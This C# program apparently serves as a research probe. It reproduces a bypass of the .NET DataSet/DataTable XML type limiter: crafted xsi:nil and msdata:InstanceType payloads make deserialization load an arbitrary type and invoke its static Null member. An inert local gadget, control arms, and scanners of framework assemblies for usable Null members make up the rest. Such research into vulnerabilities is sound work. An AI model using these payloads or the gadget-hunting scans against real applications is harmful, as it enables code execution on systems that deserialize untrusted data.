using System.Data;
using System.Reflection;
using System.Reflection.Metadata;
using System.Reflection.PortableExecutable;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Xml;
using System.Xml.Schema;
using System.Xml.Serialization;

namespace Q16Probe;

/// <summary>Benign legitimate custom type with a static Null (positive control), declared by the DataSet.</summary>
public sealed class LegitUdt : IXmlSerializable
{
    public static object Null => new LegitUdt();
    public XmlSchema? GetSchema() => null;
    public void ReadXml(XmlReader reader) => reader.Read();
    public void WriteXml(XmlWriter writer) { }
}

/// <summary>
/// E41 Q16 clean-room probe. Synthetic/inert; runs only on the Aeora public runner.
/// Reproduces the DataSet/DataTable XML typed-null TypeLimiter bypass with an app-local
/// inert gadget, its one-factor negative and positive controls, stock shared-framework
/// Null-member sweeps, and metadata-only package scans. No real target, credential,
/// customer data, production system or external service is contacted or used.
/// </summary>
public static class Program
{
    private const string GadgetAqn = "E41Q16Gadget.Gadget, Q16Gadget";
    private const string LegitAqn = "Q16Probe.LegitUdt, Q16Probe";
    private const string UnknownAqn = "Contoso.Evil.Payload, Contoso.Evil, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null";
    private const string StringAqn = "System.Text.StringBuilder, System.Private.CoreLib";
    private const string StreamAqn = "System.IO.Stream, System.Private.CoreLib";
    private const string EnumAqn = "System.Formats.Asn1.UniversalTagNumber, System.Formats.Asn1";
    private const string TypeSentinel = "Type";
    private const string SimpleSchema =
        "<xs:schema id=\"NewDataSet\" xmlns=\"\" xmlns:xs=\"http://www.w3.org/2001/XMLSchema\" xmlns:msdata=\"urn:schemas-microsoft-com:xml-msdata\">" +
        "<xs:element name=\"NewDataSet\" msdata:IsDataSet=\"true\" msdata:UseCurrentLocale=\"true\">" +
        "<xs:complexType><xs:choice minOccurs=\"0\" maxOccurs=\"unbounded\">" +
        "<xs:element name=\"T\"><xs:complexType><xs:sequence>" +
        "<xs:element name=\"C\" msdata:DataType=\"System.Object\" type=\"xs:anyType\" minOccurs=\"0\" />" +
        "</xs:sequence></xs:complexType></xs:element></xs:choice></xs:complexType></xs:element></xs:schema>";

    private static readonly List<string> s_loaded = new();
    private static string s_baseDir = ".";

    private static void OnLoad(object? sender, AssemblyLoadEventArgs e)
    {
        string? n = e.LoadedAssembly.GetName().Name;
        if (n is not null) { lock (s_loaded) s_loaded.Add(n); }
    }

    private static bool IsLoaded(string name)
    {
        lock (s_loaded) return s_loaded.Contains(name);
    }

    private static DataSet ObjectDataSet()
    {
        var ds = new DataSet("NewDataSet");
        var t = new DataTable("T");
        t.Columns.Add(new DataColumn("C", typeof(object)));
        ds.Tables.Add(t);
        return ds;
    }

    private static DataSet LegitDataSet()
    {
        var ds = new DataSet("NewDataSet");
        var t = new DataTable("T");
        t.Columns.Add(new DataColumn("C", typeof(LegitUdt)));
        ds.Tables.Add(t);
        return ds;
    }

    private static string ObjXml(string instanceType, bool nil, string text = "x")
        => $"<NewDataSet><T><C xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:msdata=\"urn:schemas-microsoft-com:xml-msdata\" xsi:nil=\"{nil.ToString().ToLowerInvariant()}\" msdata:InstanceType=\"{instanceType}\">{(nil ? "" : text)}</C></T></NewDataSet>";

    private static string InlineSchemaWithData(string dataFragment, string? schemaOverride = null)
    {
        DataSet schemaDs = ObjectDataSet();
        using var sw = new StringWriter();
        using (var xw = XmlWriter.Create(sw, new XmlWriterSettings { Indent = false }))
        {
            schemaDs.WriteXmlSchema(xw);
        }
        string schema = schemaOverride ?? sw.ToString();
        int decl = schema.IndexOf("?>", StringComparison.Ordinal);
        if (schema.StartsWith("<?xml", StringComparison.Ordinal) && decl >= 0)
            schema = schema[(decl + 2)..];
        return "<NewDataSet>" + schema + dataFragment + "</NewDataSet>";
    }

    private static Func<string, DataSet> Reader(Func<DataSet> make)
    {
        return xml =>
        {
            DataSet ds = make();
            ds.ReadXml(new StringReader(xml));
            return ds;
        };
    }

    private static IEnumerable<object?> DsValues(DataSet ds)
    {
        foreach (DataTable t in ds.Tables)
        {
            foreach (DataRow r in t.Rows)
            {
                foreach (DataColumn c in t.Columns)
                {
                    yield return r[c];
                }
            }
        }
    }

    private sealed class ReadSummary
    {
        public bool Ok;
        public string ExType = "";
        public string ExMsg = "";
        public List<string> ValueTypes = new();
        public bool AnyValueIsType;
        public string Cctor = "";
        public string Getter = "";
        public bool LoadedBefore;
        public bool LoadedAfter;
        public bool Marker;
        public bool Victim;
        public bool GadgetDir;
    }

    private static bool ArmPass(string name, ReadSummary s)
    {
        bool cctor = s.Cctor.Length > 0;
        bool getter = s.Getter.Length > 0;
        return name switch
        {
            "A" or "F" or "I" or "K" => s.Ok && cctor && getter && s.ValueTypes.Any(t => t.Contains("E41Q16Gadget.Gadget")),
            "H" => !s.Ok && s.ExMsg.Contains("mismatch with column type") && cctor && getter,
            "B" or "G" => !s.Ok && s.ExMsg.Contains("is not allowed here") && !cctor && !getter,
            "J" => !s.Ok && s.ExMsg.Contains("is not allowed here") && !cctor,
            "C" => !s.Ok && !cctor && s.ExType.Contains("ArgumentNullException"),
            "D" => !s.Ok && !cctor && s.ExMsg.Contains("does not contain static Null property or field"),
            "E" => s.Ok && !cctor && s.ValueTypes.Any(t => t.Contains("Q16Probe.LegitUdt")),
            "L" => s.Ok && !cctor && s.ValueTypes.Any(t => t.Contains("NullStream")),
            "M" => s.Ok && !cctor && s.ValueTypes.Any(t => t == "System.Formats.Asn1.UniversalTagNumber"),
            "N" => s.Ok && !cctor && s.AnyValueIsType,
            _ => false
        };
    }

    private static void RunArm<T>(string name, string note, string xml, Func<string, T> read, Func<T, IEnumerable<object?>> values)
    {
        string basePath = Path.Combine(s_baseDir, name);
        Directory.CreateDirectory(basePath);
        string marker = Path.Combine(basePath, "marker");
        Environment.SetEnvironmentVariable("E41_Q16_MARKER", marker);
        if (File.Exists(marker)) File.Delete(marker);
        string victim = marker + ".victim";
        File.WriteAllText(victim, "benign lab victim file\n");
        string gdir = Path.Combine(basePath, "q16_gadget_dir");
        if (Directory.Exists(gdir)) Directory.Delete(gdir, recursive: true);
        string payload = Path.Combine(basePath, "payload.xml");
        File.WriteAllText(payload, xml);

        Console.WriteLine($"\n[ARM {name}] {note}");
        Console.WriteLine($"  PAYLOAD={payload}");
        bool loadedBefore = IsLoaded("Q16Gadget");
        Console.WriteLine($"  gadget_assembly_loaded_before={loadedBefore}");

        var sum = new ReadSummary { LoadedBefore = loadedBefore };
        try
        {
            T result = read(xml);
            Console.WriteLine("  READXML=OK");
            sum.Ok = true;
            foreach (object? v in values(result))
            {
                if (v is null)
                {
                    Console.WriteLine("  value=<null>");
                    sum.ValueTypes.Add("<null>");
                    continue;
                }
                if (v is Type) sum.AnyValueIsType = true;
                string tn = v.GetType().FullName ?? v.GetType().Name;
                sum.ValueTypes.Add(tn);
                Console.WriteLine($"  value={tn} isDBNull={v is DBNull}");
            }
        }
        catch (Exception ex)
        {
            sum.ExType = ex.GetType().FullName ?? ex.GetType().Name;
            sum.ExMsg = ex.Message.Replace("\n", " | ");
            Console.WriteLine($"  READXML=EXCEPTION {sum.ExType}: {sum.ExMsg}");
            for (Exception? inner = ex.InnerException; inner is not null; inner = inner.InnerException)
                Console.WriteLine($"    INNER {inner.GetType().FullName}: {inner.Message.Replace("\n", " | ")}");
        }

        sum.Cctor = Environment.GetEnvironmentVariable("E41_Q16_CCTOR") ?? "";
        sum.Getter = Environment.GetEnvironmentVariable("E41_Q16_GETTER") ?? "";
        sum.LoadedAfter = IsLoaded("Q16Gadget");
        sum.Marker = File.Exists(marker);
        sum.Victim = File.Exists(victim);
        sum.GadgetDir = Directory.Exists(gdir);
        Console.WriteLine($"  gadget_assembly_loaded_after={sum.LoadedAfter}");
        Console.WriteLine($"  MARKER_FILE={sum.Marker}");
        Console.WriteLine($"  ENV_CCTOR={(sum.Cctor.Length == 0 ? "<unset>" : sum.Cctor)}");
        Console.WriteLine($"  ENV_GETTER={(sum.Getter.Length == 0 ? "<unset>" : sum.Getter)}");
        Console.WriteLine($"  VICTIM_FILE_AFTER={sum.Victim}");
        Console.WriteLine($"  GADGET_DIR_AFTER={sum.GadgetDir}");

        bool pass = ArmPass(name, sum);
        Console.WriteLine($"  ARM_RESULT={(pass ? "PASS" : "FAIL")}");
    }

    private static void RunDataTableArm()
    {
        var shape = new DataTable("T");
        shape.Columns.Add("C", typeof(string));
        shape.Rows.Add("x");
        string shapeXml;
        using (var sw = new StringWriter())
        {
            shape.WriteXml(sw, XmlWriteMode.IgnoreSchema);
            shapeXml = sw.ToString();
        }
        Console.WriteLine("\n[DATATABLE SHAPE XML]");
        Console.WriteLine(shapeXml.TrimEnd());
        string replacement = "<C xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:msdata=\"urn:schemas-microsoft-com:xml-msdata\" xsi:nil=\"true\" msdata:InstanceType=\"" + GadgetAqn + "\" />";
        string payload = Regex.Replace(shapeXml, "<C(?:\\s[^>]*)?>x</C>", replacement);
        if (payload == shapeXml)
            Console.WriteLine("[DATATABLE SHAPE] regex did not substitute the row value");
        RunArm("K", "DataTable.ReadXml + existing object column + xsi:nil + gadget",
            payload,
            xml =>
            {
                var t = new DataTable("T");
                t.Columns.Add(new DataColumn("C", typeof(object)));
                t.ReadXml(new StringReader(xml));
                return t;
            },
            t => t.Rows.Cast<DataRow>().SelectMany(r => r.ItemArray));
    }

    private static void RunArmByName(string arm)
    {
        switch (arm.ToUpperInvariant())
        {
            case "A":
                RunArm("A", "object column + xsi:nil=true + attacker msdata:InstanceType (gadget)",
                    ObjXml(GadgetAqn, nil: true), Reader(ObjectDataSet), DsValues);
                break;
            case "B":
                RunArm("B", "object column + xsi:nil=false + same attacker msdata:InstanceType (TypeLimiter control)",
                    ObjXml(GadgetAqn, nil: false), Reader(ObjectDataSet), DsValues);
                break;
            case "C":
                RunArm("C", "object column + xsi:nil=true + unknown assembly type name (negative control)",
                    ObjXml(UnknownAqn, nil: true), Reader(ObjectDataSet), DsValues);
                break;
            case "D":
                RunArm("D", "object column + xsi:nil=true + existing type with no static Null (negative control)",
                    ObjXml(StringAqn, nil: true), Reader(ObjectDataSet), DsValues);
                break;
            case "E":
                RunArm("E", "declared legitimate custom column + xsi:nil=true + own type (positive control)",
                    ObjXml(LegitAqn, nil: true), Reader(LegitDataSet), DsValues);
                break;
            case "F":
                RunArm("F", "empty DataSet + self-contained inline schema (object column) + xsi:nil + gadget",
                    InlineSchemaWithData($"<T><C xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:msdata=\"urn:schemas-microsoft-com:xml-msdata\" xsi:nil=\"true\" msdata:InstanceType=\"{GadgetAqn}\" /></T>"),
                    Reader(() => new DataSet()), DsValues);
                break;
            case "G":
                RunArm("G", "empty DataSet + self-contained inline schema + non-nil gadget (TypeLimiter control)",
                    InlineSchemaWithData($"<T><C xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:msdata=\"urn:schemas-microsoft-com:xml-msdata\" msdata:InstanceType=\"{GadgetAqn}\">x</C></T>"),
                    Reader(() => new DataSet()), DsValues);
                break;
            case "H":
                RunArm("H", "declared legitimate custom column + xsi:nil=true + arbitrary non-declared gadget type",
                    ObjXml(GadgetAqn, nil: true), Reader(LegitDataSet), DsValues);
                break;
            case "I":
                RunArm("I", "empty DataSet + portable inline schema (msdata:DataType=System.Object) + xsi:nil + gadget",
                    InlineSchemaWithData($"<T><C xmlns:xsi=\"http://www.w3.org/2001/XMLSchema-instance\" xmlns:msdata=\"urn:schemas-microsoft-com:xml-msdata\" xsi:nil=\"true\" msdata:InstanceType=\"{GadgetAqn}\" /></T>", SimpleSchema),
                    Reader(() => new DataSet()), DsValues);
                break;
            case "J":
                {
                    string gadgetSchema = SimpleSchema.Replace("msdata:DataType=\"System.Object\"", $"msdata:DataType=\"{GadgetAqn}\"");
                    RunArm("J", "empty DataSet + inline schema declaring attacker gadget as column DataType (TypeLimiter schema control)",
                        InlineSchemaWithData("<T><C /></T>", gadgetSchema), Reader(() => new DataSet()), DsValues);
                    break;
                }
            case "K":
                RunDataTableArm();
                break;
            case "L":
                RunArm("L", "object column + xsi:nil=true + stock System.IO.Stream public static Null field (inert stock member access)",
                    ObjXml(StreamAqn, nil: true), Reader(ObjectDataSet), DsValues);
                break;
            case "M":
                RunArm("M", "object column + xsi:nil=true + stock enum UniversalTagNumber.Null (inert stock enum constant)",
                    ObjXml(EnumAqn, nil: true), Reader(ObjectDataSet), DsValues);
                break;
            case "N":
                RunArm("N", "object column + msdata:InstanceType=Type sentinel (Type handle, no activation)",
                    ObjXml(TypeSentinel, nil: false, text: StringAqn), Reader(ObjectDataSet), DsValues);
                break;
            default:
                Console.Error.WriteLine($"unknown arm '{arm}'");
                break;
        }
    }

    private static void Info()
    {
        Console.WriteLine($"utc={DateTime.UtcNow:o}");
        Console.WriteLine($"runtime={Environment.Version} framework={RuntimeInformation.FrameworkDescription}");
        Console.WriteLine($"os={RuntimeInformation.OSDescription} arch={RuntimeInformation.ProcessArchitecture}");
        Console.WriteLine($"runtime_dir={RuntimeEnvironment.GetRuntimeDirectory()}");
        Console.WriteLine($"user={Environment.UserName} pid={Environment.ProcessId}");
        Assembly dataAsm = typeof(DataSet).Assembly;
        Console.WriteLine($"system.data assembly={dataAsm.GetName().Name} version={dataAsm.GetName().Version} file={dataAsm.Location}");
        using (var h = SHA256.Create())
        using (var fs = File.OpenRead(dataAsm.Location))
            Console.WriteLine($"system.data sha256={Convert.ToHexString(h.ComputeHash(fs)).ToLowerInvariant()}");
        string tpa = (string?)AppContext.GetData("TRUSTED_PLATFORM_ASSEMBLIES") ?? "";
        Console.WriteLine($"tpa_count={tpa.Split(Path.PathSeparator, StringSplitOptions.RemoveEmptyEntries).Length}");
    }

    private static void ScanTpa()
    {
        Console.WriteLine($"tpa_scan_utc={DateTime.UtcNow:o} runtime={Environment.Version}");
        string tpa = (string?)AppContext.GetData("TRUSTED_PLATFORM_ASSEMBLIES") ?? "";
        string[] paths = tpa.Split(Path.PathSeparator, StringSplitOptions.RemoveEmptyEntries);
        int loaded = 0, failures = 0, typesCount = 0, nullTotal = 0, nonEnum = 0, enumCount = 0;
        int selfExcluded = 0, moduleInits = 0;
        var seenNames = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        var loadedByName = new Dictionary<string, Assembly>(StringComparer.OrdinalIgnoreCase);
        foreach (Assembly a in AppDomain.CurrentDomain.GetAssemblies())
        {
            string? n0 = a.GetName().Name;
            if (n0 is not null && !loadedByName.ContainsKey(n0)) loadedByName[n0] = a;
        }
        foreach (string path in paths)
        {
            if (!File.Exists(path)) continue;
            string simple = Path.GetFileNameWithoutExtension(path);
            if (!seenNames.Add(simple)) continue;
            Assembly asm;
            if (loadedByName.TryGetValue(simple, out Assembly? existing))
            {
                asm = existing;
            }
            else
            {
                try
                {
                    asm = Assembly.LoadFrom(path);
                    loadedByName[simple] = asm;
                }
                catch (Exception ex)
                {
                    try
                    {
                        asm = Assembly.Load(new AssemblyName(simple));
                        loadedByName[simple] = asm;
                    }
                    catch (Exception ex2)
                    {
                        failures++;
                        Console.WriteLine($"LOADFAIL\t{path}\t{ex.GetType().Name}: {ex.Message}\tFALLBACK {ex2.GetType().Name}: {ex2.Message}");
                        continue;
                    }
                }
            }
            loaded++;
            string asmName = asm.GetName().Name ?? "";
            bool self = asmName is "Q16Probe" or "Q16Gadget";
            Type[] types;
            try { types = asm.GetTypes(); }
            catch (ReflectionTypeLoadException ex)
            {
                types = ex.Types.Where(t => t is not null).ToArray()!;
            }
            catch (Exception ex)
            {
                failures++;
                Console.WriteLine($"TYPEFAIL\t{path}\t{ex.GetType().Name}: {ex.Message}");
                continue;
            }
            foreach (Type t in types)
            {
                try
                {
                    typesCount++;
                    PropertyInfo? prop = t.GetProperty("Null", BindingFlags.Public | BindingFlags.Static);
                    FieldInfo? field = t.GetField("Null", BindingFlags.Public | BindingFlags.Static);
                    if (prop is not null || field is not null)
                    {
                        if (self)
                        {
                            selfExcluded++;
                        }
                        else
                        {
                            if (prop is not null)
                            {
                                nullTotal++;
                                if (t.IsEnum) enumCount++; else nonEnum++;
                                Console.WriteLine($"NULLMEMBER\t{asmName}\t{t.FullName}\tPROPERTY\tENUM={t.IsEnum}");
                            }
                            if (field is not null)
                            {
                                nullTotal++;
                                if (t.IsEnum) enumCount++; else nonEnum++;
                                Console.WriteLine($"NULLMEMBER\t{asmName}\t{t.FullName}\tFIELD\tENUM={t.IsEnum}");
                            }
                        }
                    }
                    foreach (MethodInfo m in t.GetMethods(BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Static | BindingFlags.DeclaredOnly))
                    {
                        try
                        {
                            if (m.GetCustomAttribute<ModuleInitializerAttribute>() is not null)
                            {
                                moduleInits++;
                                Console.WriteLine($"MODINITATTR\t{asmName}\t{t.FullName}\t{m.Name}");
                            }
                        }
                        catch { }
                    }
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"TYPESCANERR\t{asmName}\t{t.FullName}\t{ex.GetType().Name}: {ex.Message}");
                }
            }
        }
        Console.WriteLine($"TPA_SUMMARY\tpaths={paths.Length}\tloaded={loaded}\tfailures={failures}\ttypes={typesCount}\tnull_total={nullTotal}\tnull_non_enum={nonEnum}\tnull_enum={enumCount}\tself_excluded={selfExcluded}\tmodule_initializer_attrs={moduleInits}");
    }

    private static void ScanShared()
    {
        string baseDir = RuntimeEnvironment.GetRuntimeDirectory()
            .TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);
        var di = new DirectoryInfo(baseDir);
        string ver = di.Name;
        string sharedRoot = di.Parent!.Parent!.FullName;
        Console.WriteLine($"scan_shared_utc={DateTime.UtcNow:o} runtime={Environment.Version} version_dir={ver} shared_root={sharedRoot}");
        foreach (string fw in new[] { "Microsoft.NETCore.App", "Microsoft.AspNetCore.App", "Microsoft.WindowsDesktop.App" })
        {
            string p = Path.Combine(sharedRoot, fw, ver);
            Console.WriteLine($"SHARED_CANDIDATE\t{fw}\t{p}\texists={Directory.Exists(p)}");
            if (Directory.Exists(p)) ScanMeta(p, $"{fw}/{ver}");
        }
    }

    private static void ScanMetaRoot(string root)
    {
        if (string.IsNullOrEmpty(root) || !Directory.Exists(root))
        {
            Console.WriteLine($"SCANMETA_ERR root_missing={root}");
            return;
        }
        ScanMeta(root, "root");
    }

    private static void ScanMeta(string root, string label)
    {
        Console.WriteLine($"SCANMETA_BEGIN\t{label}\t{root}");
        int assemblies = 0, candidates = 0, moduleInits = 0, moduleCctors = 0, errors = 0;
        string[] files = Directory.GetFiles(root, "*.dll", SearchOption.AllDirectories);
        Array.Sort(files, StringComparer.Ordinal);
        foreach (string dll in files)
        {
            string fileName = Path.GetFileName(dll);
            if (fileName.EndsWith(".resources.dll", StringComparison.OrdinalIgnoreCase)) continue;
            string rel = Path.GetRelativePath(root, dll);
            string[] segs = rel.Split(new[] { Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar }, StringSplitOptions.RemoveEmptyEntries);
            if (segs.Any(s => s is "ref" or "analyzers" or "build" or "buildTransitive" or "tools" or "contentFiles")) continue;
            try
            {
                using var fs = File.OpenRead(dll);
                using var pe = new PEReader(fs);
                if (!pe.HasMetadata) continue;
                assemblies++;
                MetadataReader r = pe.GetMetadataReader();
                foreach (TypeDefinitionHandle th in r.TypeDefinitions)
                {
                    TypeDefinition td = r.GetTypeDefinition(th);
                    string typeName = GetTypeName(r, td);
                    bool hasCctor = false;
                    foreach (MethodDefinitionHandle mh0 in td.GetMethods())
                    {
                        if (r.GetString(r.GetMethodDefinition(mh0).Name) == ".cctor") { hasCctor = true; break; }
                    }

                    foreach (FieldDefinitionHandle fh in td.GetFields())
                    {
                        FieldDefinition fd = r.GetFieldDefinition(fh);
                        if (r.GetString(fd.Name) != "Null") continue;
                        FieldAttributes fa = fd.Attributes;
                        if (((fa & FieldAttributes.FieldAccessMask) == FieldAttributes.Public) && (fa & FieldAttributes.Static) != 0)
                        {
                            candidates++;
                            string kind = (fa & FieldAttributes.Literal) != 0 ? "FIELD_LITERAL" : "FIELD_STATIC";
                            Console.WriteLine($"NULLMEMBER\t{label}\t{rel}\t{typeName}\t{kind}\tHAS_CCTOR={hasCctor}");
                        }
                    }

                    foreach (MethodDefinitionHandle mh in td.GetMethods())
                    {
                        MethodDefinition md = r.GetMethodDefinition(mh);
                        string mname = r.GetString(md.Name);
                        MethodAttributes ma = md.Attributes;
                        if (mname == "get_Null" && ((ma & MethodAttributes.MemberAccessMask) == MethodAttributes.Public) && (ma & MethodAttributes.Static) != 0)
                        {
                            candidates++;
                            Console.WriteLine($"NULLMEMBER\t{label}\t{rel}\t{typeName}\tPROP_GETTER\tHAS_CCTOR={hasCctor}");
                        }
                        if (typeName == "<Module>" && mname == ".cctor")
                        {
                            moduleCctors++;
                            Console.WriteLine($"MODCCTOR\t{label}\t{rel}\t{typeName}\t{mname}");
                        }
                        foreach (CustomAttributeHandle ah in md.GetCustomAttributes())
                        {
                            CustomAttribute ca = r.GetCustomAttribute(ah);
                            if (AttributeTypeName(r, ca) == "System.Runtime.CompilerServices.ModuleInitializerAttribute")
                            {
                                moduleInits++;
                                Console.WriteLine($"MODINIT\t{label}\t{rel}\t{typeName}\t{mname}");
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                errors++;
                Console.Error.WriteLine($"ERR\t{rel}\t{ex.GetType().Name}: {ex.Message}");
            }
        }
        Console.WriteLine($"SCANMETA_SUMMARY\t{label}\tassemblies={assemblies}\tnull_candidates={candidates}\tmodule_initializers={moduleInits}\tmodule_cctors={moduleCctors}\terrors={errors}");
    }

    private static string AttributeTypeName(MetadataReader r, CustomAttribute ca)
    {
        EntityHandle parent;
        if (ca.Constructor.Kind == HandleKind.MethodDefinition)
        {
            parent = r.GetMethodDefinition((MethodDefinitionHandle)ca.Constructor).GetDeclaringType();
        }
        else if (ca.Constructor.Kind == HandleKind.MemberReference)
        {
            parent = r.GetMemberReference((MemberReferenceHandle)ca.Constructor).Parent;
        }
        else
        {
            return "";
        }
        if (parent.Kind == HandleKind.TypeDefinition)
        {
            TypeDefinition td = r.GetTypeDefinition((TypeDefinitionHandle)parent);
            return Join(r.GetString(td.Namespace), r.GetString(td.Name));
        }
        if (parent.Kind == HandleKind.TypeReference)
        {
            TypeReference tr = r.GetTypeReference((TypeReferenceHandle)parent);
            return Join(r.GetString(tr.Namespace), r.GetString(tr.Name));
        }
        return "";
    }

    private static string GetTypeName(MetadataReader r, TypeDefinition td)
    {
        string name = r.GetString(td.Name);
        if (td.IsNested) return GetTypeName(r, r.GetTypeDefinition(td.GetDeclaringType())) + "+" + name;
        return Join(r.GetString(td.Namespace), name);
    }

    private static string Join(string ns, string name) => string.IsNullOrEmpty(ns) ? name : ns + "." + name;

    public static int Main(string[] args)
    {
        string mode = "", arm = "", root = "", baseDir = "";
        for (int i = 0; i < args.Length; i++)
        {
            switch (args[i])
            {
                case "--mode" when i + 1 < args.Length: mode = args[++i]; break;
                case "--arm" when i + 1 < args.Length: arm = args[++i]; break;
                case "--root" when i + 1 < args.Length: root = args[++i]; break;
                case "--base" when i + 1 < args.Length: baseDir = args[++i]; break;
            }
        }
        AppDomain.CurrentDomain.AssemblyLoad += OnLoad;
        switch (mode)
        {
            case "info":
                Info();
                return 0;
            case "scan-tpa":
                ScanTpa();
                return 0;
            case "scan-shared":
                ScanShared();
                return 0;
            case "scan-meta":
                ScanMetaRoot(root);
                return 0;
            case "arm":
                s_baseDir = baseDir.Length > 0 ? baseDir : Path.Combine(Path.GetTempPath(), "e41-q16");
                RunArmByName(arm);
                return 0;
            default:
                Console.Error.WriteLine("usage: Q16Probe --mode info|scan-tpa|scan-shared|scan-meta|arm [--arm A..N] [--root dir] [--base dir]");
                return 2;
        }
    }
}
